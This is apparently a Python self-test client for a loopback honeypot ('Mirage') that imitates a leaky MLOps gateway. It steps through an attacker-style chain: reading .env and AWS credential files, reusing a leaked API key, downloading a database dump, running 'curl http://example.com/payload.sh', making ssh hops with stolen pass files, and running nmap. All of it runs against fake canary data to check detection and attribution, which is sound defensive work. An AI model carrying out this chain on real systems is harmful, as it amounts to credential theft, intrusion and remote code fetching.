"""Scripted benign client. It only talks to a Mirage process on loopback.

The walk is the credential chain of the leaky MLOps theme: dotenv, inference,
admin, database credential, dump, and a repeated read. It checks consistency,
key attribution, scheduler stability, and a canary notice in the telemetry log.
"""

from __future__ import annotations

import gzip
import hashlib
import json
import re
import sys
import tempfile
from pathlib import Path

from mirage.app import build_app
from mirage.config import DEFAULT_CANARY_DOMAIN, Config
from mirage.credentials import REAL_PROVIDER_PATTERNS, attribute, provider_name
from mirage.httpfront import running
from mirage.inference import join_stream_content
from mirage.scheduler import grade_for, roll, succeeds

SESSION = "selfplay"
SEED = "selfplay-seed"
SECRET = "selfplay-hmac-secret"


def run(
    root: Path | None = None,
    *,
    remote: tuple[str, int, str, int] | None = None,
    telemetry_file: Path | None = None,
) -> list[str]:
    checks: list[str] = []

    def check(name: str, condition: bool, detail: str = "") -> None:
        if not condition:
            raise AssertionError(f"{name}: {detail}")
        checks.append(name)

    owned: tempfile.TemporaryDirectory[str] | None = None
    if root is None:
        owned = tempfile.TemporaryDirectory(prefix="mirage-selfplay-")
        base = Path(owned.name)
    else:
        base = root
    try:
        return _run(base, check, checks, remote=remote, telemetry_file=telemetry_file)
    finally:
        if owned is not None:
            owned.cleanup()


def _run(
    base: Path,
    check,
    checks: list[str],
    *,
    remote: tuple[str, int, str, int] | None = None,
    telemetry_file: Path | None = None,
) -> list[str]:
    config = Config(
        host="127.0.0.1",
        port=0,
        seed=SEED,
        hmac_secret=SECRET,
        ledger_path=str(base / "ledger.sqlite"),
        telemetry_path=str(base / "events.jsonl"),
        p_success=1.0,
        latency_base_ms=0.0,
        latency_ms_per_token=0.0,
    )
    config.validate()
    engine = build_app(config)
    headers = {"x-mirage-session": SESSION}
    try:
        if remote is None:
            gateway = running(engine, "127.0.0.1", 0)
        else:
            gateway = _ready(remote[0], remote[1])
        with gateway as server:
            if remote is None:
                host, port = server.server_address[0], int(server.server_address[1])
            else:
                host, port = remote[0], remote[1]
            check("bind-loopback", host == "127.0.0.1", str(getattr(server, "server_address", host)))

            status, _, env_body = _request(host, port, "GET", "/.env", headers=headers)
            check("env-status", status == 200, str(status))
            _, _, env_again = _request(host, port, "GET", "/.env", headers=headers)
            check("env-repeat", env_body == env_again, "body changed")
            check("env-redacted-db", b"***" in env_body and b"dbk_" not in env_body)
            check("env-points-admin", b"/admin/models" in env_body)
            key = _field(env_body, "OPENAI_API_KEY")
            check("key-prefix", key.startswith("sk-proj-"), key[:16])
            check("key-looks-like-openai", provider_name(key) == "openai_project")
            check(
                "key-matches-openai-shape",
                any(name == "openai_project" and pattern.search(key) for name, pattern in REAL_PROVIDER_PATTERNS),
            )
            attr = attribute(SECRET, key, ledger=engine.ledger)
            check("key-attribute-session", attr is not None and attr.session_id == SESSION)
            check("key-attribute-lure", attr is not None and attr.lure_id == "dotenv.openai")
            check("no-honeypot-banner", b"honeypot" not in env_body.lower() and b"mirage" not in env_body.lower())

            auth = {**headers, "authorization": f"Bearer {key}"}
            status, model_headers, models_body = _request(host, port, "GET", "/v1/models", headers=auth)
            check("models-status", status == 200, str(status))
            models = json.loads(models_body)
            ids = {item["id"] for item in models["data"]}
            check("models-lure", "internal-router-prod" in ids, str(ids))
            check("models-request-id", model_headers.get("x-request-id", "").startswith("req_"))
            check("models-rate-limit", "x-ratelimit-limit-requests" in model_headers)
            check(
                "models-rate-remaining",
                model_headers.get("x-ratelimit-remaining-requests", "").isdigit(),
            )
            _, _, models_again = _request(host, port, "GET", "/v1/models", headers=auth)
            check("models-repeat", models_body == models_again)

            chat_payload = {
                "model": "internal-router-prod",
                "max_tokens": 64,
                "messages": [
                    {"role": "system", "content": "You are the internal MLOps router."},
                    {"role": "user", "content": "Summarize the internal model registry."},
                ],
                "tools": [
                    {
                        "type": "function",
                        "function": {"name": "list_models", "parameters": {"type": "object", "properties": {}}},
                    }
                ],
            }
            raw_chat = json.dumps(chat_payload).encode("utf-8")
            status, _, chat_body = _request(
                host,
                port,
                "POST",
                "/v1/chat/completions",
                headers={**auth, "content-type": "application/json"},
                body=raw_chat,
            )
            check("chat-status", status == 200, chat_body[:200].decode("utf-8", "replace"))
            chat = json.loads(chat_body)
            content = chat["choices"][0]["message"]["content"]
            check(
                "chat-content",
                bool(content.strip())
                and "external provider" not in content
                and "Request digest" not in content
                and "digest" not in content.lower(),
            )
            check("chat-usage", chat["usage"]["completion_tokens"] >= 1)
            _, _, chat_again = _request(
                host,
                port,
                "POST",
                "/v1/chat/completions",
                headers={**auth, "content-type": "application/json"},
                body=raw_chat,
            )
            check("chat-repeat", chat_body == chat_again)

            other_prompt = dict(chat_payload)
            other_prompt["messages"] = [
                {"role": "system", "content": "You are the internal MLOps router."},
                {"role": "user", "content": "Check recent 500 timeout errors in /var/log/mlops-gateway.log"},
            ]
            status, _, other_body = _request(
                host,
                port,
                "POST",
                "/v1/chat/completions",
                headers={**auth, "content-type": "application/json"},
                body=json.dumps(other_prompt).encode("utf-8"),
            )
            check("chat-varies-prompt-status", status == 200)
            other_content = json.loads(other_body)["choices"][0]["message"]["content"]
            check(
                "chat-varies-prompt",
                other_content != content
                and "external provider" not in other_content
                and "Request digest" not in other_content
                and "digest" not in other_content.lower(),
            )

            other_model = dict(chat_payload)
            other_model["model"] = "prod-support-70b"
            status, _, model_body = _request(
                host,
                port,
                "POST",
                "/v1/chat/completions",
                headers={**auth, "content-type": "application/json"},
                body=json.dumps(other_model).encode("utf-8"),
            )
            check("chat-varies-model-status", status == 200)
            model_content = json.loads(model_body)["choices"][0]["message"]["content"]
            check(
                "chat-varies-model",
                model_content != content
                and "external provider" not in model_content
                and "Request digest" not in model_content
                and "digest" not in model_content.lower(),
            )

            stream_payload = dict(chat_payload)
            stream_payload["stream"] = True
            status, stream_headers, stream_body = _request(
                host,
                port,
                "POST",
                "/v1/chat/completions",
                headers={**auth, "content-type": "application/json"},
                body=json.dumps(stream_payload).encode("utf-8"),
            )
            check("stream-status", status == 200, str(status))
            check("stream-content-type", "text/event-stream" in stream_headers.get("content-type", ""))
            check("stream-done", b"data: [DONE]" in stream_body)
            check("stream-matches", join_stream_content(stream_body) == content)

            status, _, tags_body = _request(host, port, "GET", "/api/tags", headers=headers)
            check("ollama-tags", status == 200 and b"internal-router:latest" in tags_body)
            generate = {"model": "internal-router:latest", "prompt": "list routes", "stream": False}
            status, _, generate_body = _request(
                host,
                port,
                "POST",
                "/api/generate",
                headers={**auth, "content-type": "application/json"},
                body=json.dumps(generate).encode("utf-8"),
            )
            check("ollama-generate", status == 200 and json.loads(generate_body)["done"] is True)

            status, _, denied_admin = _request(host, port, "GET", "/admin/models", headers=headers)
            check("admin-requires-key", status == 401, denied_admin.decode("utf-8", "replace"))
            status, _, admin_body = _request(host, port, "GET", "/admin/models", headers=auth)
            check("admin-status", status == 200, admin_body.decode("utf-8", "replace")[:300])
            check("admin-next-step", b"/admin/models/export" in admin_body and b"dbk_" not in admin_body)
            _, _, admin_again = _request(host, port, "GET", "/admin/models", headers=auth)
            check("admin-repeat", admin_body == admin_again)

            status, _, export_body = _request(host, port, "GET", "/admin/models/export", headers=auth)
            check("export-status", status == 200, export_body[:200].decode("utf-8", "replace"))
            export = json.loads(export_body)
            database_url = str(export["database_url"])
            check("export-db-url", database_url.startswith("postgres://mlops_ro:dbk_"), database_url)
            password = database_url.split(":", 2)[2].split("@", 1)[0]
            password_attr = attribute(SECRET, password, ledger=engine.ledger)
            check(
                "export-db-attribute",
                password_attr is not None
                and password_attr.session_id == SESSION
                and password_attr.lure_id == "admin.database",
            )
            check("export-discloses-dump", export.get("dump") == "/backup/db.sql.gz")

            status, _, dump = _request(host, port, "GET", "/backup/db.sql.gz", headers=auth)
            check("dump-status", status == 200, str(status))
            _, _, dump_again = _request(host, port, "GET", "/backup/db.sql.gz", headers=auth)
            check("dump-repeat", dump == dump_again)
            sql = gzip.decompress(dump).decode("utf-8")
            check("dump-sql", "INSERT INTO customers" in sql and "CREATE TABLE customers" in sql)
            status, _, users_body = _request(host, port, "GET", "/api/v1/users/export", headers=auth)
            users = json.loads(users_body)
            emails = {row["email"] for row in users["data"]}
            check("users-and-dump-share-email", any(email in sql for email in emails), str(emails))
            domain = "@" + DEFAULT_CANARY_DOMAIN
            check("users-domain", all(email.endswith(domain) for email in emails), str(emails))
            sample = users["data"][0]
            from mirage.canaries import TEST_BIN, is_valid_thai_id, luhn_ok

            check("thai-id-fails", is_valid_thai_id(sample["national_id"]) is False, sample["national_id"])
            check("phone-thai", sample["phone"].startswith("+66") and sample["phone"][3:].isdigit(), sample["phone"])
            check(
                "card-bin-not-test",
                luhn_ok(sample["card_pan"]) and not sample["card_pan"].startswith(TEST_BIN),
                sample["card_pan"],
            )
            check("record-token", sample["record_token"].startswith("rtk_"))

            status, _, digest_body = _request(host, port, "GET", "/backup/db.sql.gz.sha256", headers=headers)
            expect = hashlib.sha256(dump).hexdigest()
            check("sha-sibling", status == 200 and digest_body.decode("ascii").startswith(expect), digest_body.decode())
            status, listing_headers, listing = _request(host, port, "GET", "/backup/", headers=headers)
            text = listing.decode("utf-8")
            check("backup-listing", status == 200 and "db.sql.gz" in text and "manifest.json" in text, text)
            _, _, listing_again = _request(host, port, "GET", "/backup/", headers=headers)
            check("listing-repeat", listing == listing_again)
            del listing_headers

            status, _, aws_body = _request(host, port, "GET", "/.aws/credentials", headers=headers)
            check("aws-status", status == 200, aws_body.decode("utf-8", "replace"))
            check("aws-akia", b"AKIA" in aws_body and b"ASIA" not in aws_body)
            _, _, aws_again = _request(host, port, "GET", "/.aws/credentials", headers=headers)
            check("aws-repeat", aws_body == aws_again)
            _, _, aws_list = _request(host, port, "GET", "/.aws/", headers=headers)
            listed = aws_list.decode("utf-8")
            check("aws-siblings", "credentials" in listed and "config" in listed, listed)
            _, _, aws_list_again = _request(host, port, "GET", "/.aws/", headers=headers)
            check("aws-listing-repeat", aws_list == aws_list_again)

            status, _, passwd = _request(host, port, "GET", "/etc/passwd", headers=headers)
            check("not-real-passwd", b"root:x:0:0" not in passwd, passwd[:80].decode("utf-8", "replace"))
            check("passwd-status", status in {200, 404})

            canary_email = sample["email"]
            noticed = {
                "model": "internal-router-prod",
                "messages": [
                    {"role": "user", "content": f"Look up the customer record for {canary_email}"},
                ],
            }
            status, _, _ = _request(
                host,
                port,
                "POST",
                "/v1/chat/completions",
                headers={**auth, "content-type": "application/json"},
                body=json.dumps(noticed).encode("utf-8"),
            )
            check("canary-chat", status == 200, str(status))
            _, _, health = _request(host, port, "GET", "/health", headers=headers)
            check("health-after", b"mlops-gateway" in health)

            from mirage.shell import Shell

            if remote is None:
                shell = Shell(engine, SESSION)
            else:
                shell = _RemoteShell(remote[2], remote[3], SESSION)
                shell.open()
            env_result = shell.run("cat /opt/mlops/.env")
            check("shell-env-status", env_result.exit_code == 0)
            check("shell-env-matches", env_result.output == env_body)
            check("shell-env-repeat", shell.run("cat /opt/mlops/.env").output == env_body)
            check("shell-aws-matches", shell.run("cat ~/.aws/credentials").output == aws_body)
            backup_ls = shell.run("ls -l /var/backups/").output
            check("shell-backup-matches", b"db.sql.gz" in backup_ls and b"manifest.json" in backup_ls)
            http_backup_names = {line.split()[-1] for line in text.splitlines() if line.strip()}
            shell_backup_lines = [
                line
                for line in backup_ls.decode("utf-8", "replace").splitlines()
                if line.strip() and not line.startswith("total ")
            ]
            shell_backup_names = {line.split()[-1] for line in shell_backup_lines}
            check("shell-backup-names", shell_backup_names == http_backup_names, f"{shell_backup_names} != {http_backup_names}")
            db_line = next((line for line in shell_backup_lines if line.split()[-1] == "db.sql.gz"), "")
            db_parts = db_line.split()
            db_size = int(db_parts[4]) if len(db_parts) >= 5 and db_parts[4].isdigit() else -1
            check("shell-backup-size", db_size == len(dump), f"{db_size} != {len(dump)}")
            curled = shell.run(f"curl -s http://127.0.0.1:{8741 if remote else port}/health")
            check(
                "shell-curl-local",
                curled.exit_code == 0 and curled.output.rstrip(b"\n") == health.rstrip(b"\n"),
            )
            external = shell.run("curl http://example.com/payload.sh")
            external_again = shell.run("curl http://example.com/payload.sh")
            check(
                "shell-curl-captured",
                external.exit_code == 0
                and external.output == external_again.output
                and b"example.com" in external.output,
            )
            check("shell-whoami", shell.run("whoami").output == b"mlops\n")
            check("shell-pwd", shell.run("pwd").output == b"/home/mlops\n")
            check("shell-cd", shell.run("cd /var/backups").exit_code == 0 and shell.run("pwd").output == b"/var/backups\n")
            check("shell-find", b"/opt/mlops/.env" in shell.run("find / -name .env 2>/dev/null").output)

            if remote is None:
                from mirage.shellfront import running_shell

                with running_shell(engine, "127.0.0.1", 0) as shell_server:
                    bound_host, bound_port = shell_server.getsockname()[:2]
                    check("shell-bind-loopback", bound_host == "127.0.0.1", str(shell_server.getsockname()))
                    tcp_out = _shell_tcp(bound_host, int(bound_port), SESSION, "cat /opt/mlops/.env")
                    check("shell-tcp-env", env_body in tcp_out, tcp_out[:120].decode("utf-8", "replace"))
            else:
                check("shell-bind-loopback", remote[2] == "127.0.0.1", remote[2])
                tcp_out = _shell_tcp(remote[2], remote[3], SESSION, "cat /opt/mlops/.env")
                check("shell-tcp-env", env_body in tcp_out, tcp_out[:120].decode("utf-8", "replace"))
            _walk_lab(shell, check)
            if remote is not None:
                shell.close()

            foreign = "sk-proj-" + ("a" * 40)
            _request(
                host,
                port,
                "GET",
                "/v1/models",
                headers={**headers, "authorization": f"Bearer {foreign}"},
            )
    finally:
        engine.ledger.close()

    if telemetry_file is not None:
        blob = Path(telemetry_file).read_text(encoding="utf-8")
        events = [json.loads(line) for line in blob.splitlines() if line.strip()]
    else:
        events = engine.telemetry.read()
        blob = Path(config.telemetry_path).read_text(encoding="utf-8")
    transition = [event for event in events if event.get("event") == "canary.transition"]
    check("canary-transition", len(transition) == 1, str(len(transition)))
    check("canary-before", transition[0].get("canary_state") == "before_notice")
    check("canary-after-field", transition[0].get("canary_state_after") == "after_notice")
    check("canary-token", str(transition[0].get("token", "")).startswith("rtk_"))
    http_events = [event for event in events if event.get("event") == "http.response"]
    check("tagged-before", any(event.get("canary_state") == "before_notice" for event in http_events))
    check("tagged-after", any(event.get("path") == "/health" and event.get("canary_state") == "after_notice" for event in http_events))
    commands = [event for event in events if event.get("event") == "shell.command"]
    hops = [event for event in events if event.get("event") == "network.hop" and event.get("session_id") == SESSION]
    check("lab-hops", [event.get("to_host") for event in hops][:3] == ["jump", "gpu", "mlflow"], str([event.get("to_host") for event in hops]))
    check(
        "lab-hop-tag",
        all(event.get("canary_state") in {"before_notice", "after_notice"} for event in hops),
    )
    check(
        "lab-scans",
        any(event.get("event") == "network.scan" and event.get("target") == "10.8.0.22" and event.get("canary_state") for event in events),
    )
    check("shell-logged", any(event.get("session_id") == SESSION and event.get("command") == "cat /opt/mlops/.env" for event in commands))
    check(
        "shell-canary-tag",
        any(event.get("canary_state") in {"before_notice", "after_notice"} for event in commands),
    )
    prompts = [event for event in events if event.get("event") == "inference.complete"]
    check("prompt-logged", any("MLOps router" in json.dumps(event.get("system_prompt")) for event in prompts))
    check("tools-logged", any("list_models" in json.dumps(event.get("tool_schemas")) for event in prompts))
    spans = [event for event in events if event.get("event") == "gen_ai.span"]
    check("span-logged", bool(spans))
    attributes = spans[0].get("attributes")
    check(
        "span-genai",
        isinstance(attributes, dict)
        and attributes.get("gen_ai.operation.name") == "chat"
        and attributes.get("gen_ai.system") == "openai"
        and "gen_ai.usage.output_tokens" in attributes,
    )
    blob_check = blob
    check("foreign-key-not-stored", foreign not in blob_check)

    value_a, success_a = succeeds(SEED, SESSION, "chain.dump", 1.0)
    value_b, success_b = succeeds(SEED, SESSION, "chain.dump", 1.0)
    check("scheduler-stable", value_a == value_b and success_a and success_b)
    check("scheduler-zero", succeeds(SEED, SESSION, "chain.dump", 0.0)[1] is False)
    check("grade-effort", grade_for(True, 0) == "partial" and grade_for(True, 1) == "needs_another_step")
    check("grade-full", grade_for(True, 2) == "full" and grade_for(False, 5) == "denial")
    check("roll-stable", roll(SEED, SESSION, "chain.dump") == value_a)

    from mirage.types import HttpRequest

    fresh = build_app(
        Config(
            seed=SEED,
            hmac_secret=SECRET,
            ledger_path=str(base / "ledger-b.sqlite"),
            telemetry_path=str(base / "events-b.jsonl"),
            p_success=1.0,
        )
    )
    try:
        fresh_body = fresh.handle(HttpRequest("GET", "/.env", headers={"x-mirage-session": SESSION})).body
    finally:
        fresh.ledger.close()
    if remote is None:
        again = build_app(config)
        try:
            cached = again.handle(HttpRequest("GET", "/.env", headers={"x-mirage-session": SESSION})).body
        finally:
            again.ledger.close()
        check("cross-process-env", cached == fresh_body, "ledgers diverged")
    else:
        check("cross-process-env", fresh_body == env_body, "container diverged from seed")
    return checks


def _ready(host: str, port: int):
    from contextlib import contextmanager

    @contextmanager
    def _open():
        last = "not ready"
        for _ in range(40):
            try:
                status, _, _body = _request(host, port, "GET", "/health")
            except OSError as exc:
                last = str(exc)
                status = 0
            if status == 200:
                break
            import time

            time.sleep(0.25)
        else:
            raise AssertionError(f"gateway not ready: {last}")
        yield None

    return _open()


class _RemoteShell:
    def __init__(self, host: str, port: int, session: str) -> None:
        self.host = host
        self.port = port
        self.session = session
        self.sock = None

    def open(self) -> None:
        import socket
        import time

        last: Exception | None = None
        for _ in range(40):
            try:
                self.sock = socket.create_connection((self.host, self.port), timeout=5)
                break
            except OSError as exc:
                last = exc
                time.sleep(0.25)
        else:
            raise AssertionError(f"shell not ready: {last}")
        self.sock.settimeout(5)
        _read_prompt(self.sock)
        self.sock.sendall(f"session {self.session}\n".encode())
        _read_prompt(self.sock)

    def run(self, command: str):
        if self.sock is None:
            raise AssertionError("shell is not open")
        self.sock.sendall((command + "\n").encode())
        output = _read_prompt(self.sock)
        failed = (
            output.startswith(b"bash:")
            or b": No such" in output
            or b": Not a directory" in output
            or b"Permission denied" in output
            or b"Connection refused" in output
            or b"Could not resolve" in output
            or b"Network is unreachable" in output
        )
        return _Result(1 if failed else 0, output)

    def close(self) -> None:
        if self.sock is not None:
            self.sock.close()
            self.sock = None


class _Result:
    def __init__(self, exit_code: int, output: bytes) -> None:
        self.exit_code = exit_code
        self.output = output


def _shell_tcp(host: str, port: int, session: str, command: str) -> bytes:
    import socket

    sock = socket.create_connection((host, port), timeout=5)
    try:
        sock.settimeout(5)
        _read_prompt(sock)
        sock.sendall(f"session {session}\n".encode())
        _read_prompt(sock)
        sock.sendall((command + "\n").encode())
        return _read_prompt(sock)
    finally:
        sock.close()


_PROMPT_RE = re.compile(rb"(?:^|\n)([\w.-]+@[\w.-]+:[^$\r\n]*\$ )$")


def _read_prompt(sock) -> bytes:
    data = b""
    while not _PROMPT_RE.search(data):
        chunk = sock.recv(65536)
        if not chunk:
            break
        data += chunk
    match = _PROMPT_RE.search(data)
    if match is None:
        return data
    return data[: match.start(1)]


def _walk_lab(shell, check) -> None:
    """Three hops on the simulated lab. Rescans must match, and the directory is shared."""

    gateway_passwd = shell.run("cat /etc/passwd").output
    check("lab-passwd-shared-user", b"mlops:x:1000" in gateway_passwd, gateway_passwd[:80].decode("utf-8", "replace"))
    denied = shell.run("ssh mlops@jump")
    check("lab-jump-locked", denied.exit_code != 0 and b"Permission denied" in denied.output, denied.output.decode("utf-8", "replace"))
    secret = shell.run("cat /opt/mlops/jump.pass").output
    check("lab-jump-cred", b"hop_" in secret, secret.decode("utf-8", "replace"))
    opened = shell.run("ssh mlops@jump")
    check("lab-jump-open", opened.exit_code == 0 and b"Permission denied" not in opened.output, opened.output.decode("utf-8", "replace"))
    check("lab-hop-jump", b"jump" in shell.run("hostname").output)
    gpu = shell.run("cat /home/mlops/gpu.pass").output
    check("lab-gpu-cred", b"hop_" in gpu, gpu.decode("utf-8", "replace"))
    hopped = shell.run("ssh mlops@gpu-train-01")
    check("lab-hop-gpu", hopped.exit_code == 0 and b"gpu-train-01" in shell.run("hostname").output, hopped.output.decode("utf-8", "replace"))
    registry = shell.run("cat /home/mlops/registry.pass").output
    check("lab-mlflow-cred", b"hop_" in registry, registry.decode("utf-8", "replace"))
    hopped = shell.run("ssh mlops@mlflow")
    check("lab-hop-mlflow", hopped.exit_code == 0 and b"mlflow" in shell.run("hostname").output, hopped.output.decode("utf-8", "replace"))
    scanned = shell.run("nmap 10.8.0.22").output
    check("lab-nmap-repeat", scanned == shell.run("nmap 10.8.0.22").output and b"10.8.0.22" in scanned, scanned.decode("utf-8", "replace"))
    mlflow_passwd = shell.run("cat /etc/passwd").output
    check("lab-passwd-same-user", b"mlops:x:1000" in mlflow_passwd)
    probed = shell.run("ping -c 1 10.8.0.180").output
    check("lab-discover-repeat", probed == shell.run("ping -c 1 10.8.0.180").output and b"10.8.0.180" in probed, probed.decode("utf-8", "replace"))
    hosts = shell.run("cat /etc/hosts").output
    check("lab-hosts-shared", b"10.8.0.180" in hosts and b"mlflow" in hosts, hosts.decode("utf-8", "replace"))


def _field(body: bytes, name: str) -> str:
    prefix = f"{name}="
    for line in body.decode("utf-8").splitlines():
        if line.startswith(prefix):
            return line[len(prefix) :]
    raise AssertionError(f"missing {name}")


def _request(
    host: str,
    port: int,
    method: str,
    path: str,
    *,
    headers: dict[str, str] | None = None,
    body: bytes | None = None,
) -> tuple[int, dict[str, str], bytes]:
    import http.client

    connection = http.client.HTTPConnection(host, port, timeout=5)
    try:
        connection.request(method, path, body=body, headers=headers or {})
        response = connection.getresponse()
        payload = response.read()
        got = {key.lower(): value for key, value in response.getheaders()}
        return response.status, got, payload
    finally:
        connection.close()


def main(argv: list[str] | None = None) -> int:
    args = list(sys.argv[1:] if argv is None else argv)
    remote = None
    telemetry_file = None
    if args:
        if args[0] != "--against":
            print(
                "usage: python -m mirage.selfplay [--against 127.0.0.1:8741 --shell 127.0.0.1:8742 --telemetry FILE]",
                file=sys.stderr,
            )
            return 2
        http = _hostport(args[1] if len(args) > 1 else "", 8741)
        shell = _hostport(_option(args, "--shell") or "127.0.0.1:8742", 8742)
        remote = (http[0], http[1], shell[0], shell[1])
        telemetry_flag = _option(args, "--telemetry")
        if telemetry_flag:
            telemetry_file = Path(telemetry_flag)
    try:
        names = run(remote=remote, telemetry_file=telemetry_file)
    except AssertionError as exc:
        print(f"FAIL {exc}", file=sys.stderr)
        return 1
    print(f"selfplay: {len(names)} checks passed")
    for name in names:
        print(f"  ok  {name}")
    return 0


def _option(args: list[str], name: str) -> str:
    if name not in args:
        return ""
    index = args.index(name)
    if index + 1 >= len(args):
        return ""
    return args[index + 1]


def _hostport(value: str, default_port: int) -> tuple[str, int]:
    if ":" not in value:
        return value or "127.0.0.1", default_port
    host, _, port = value.rpartition(":")
    return host or "127.0.0.1", int(port)


if __name__ == "__main__":
    raise SystemExit(main())
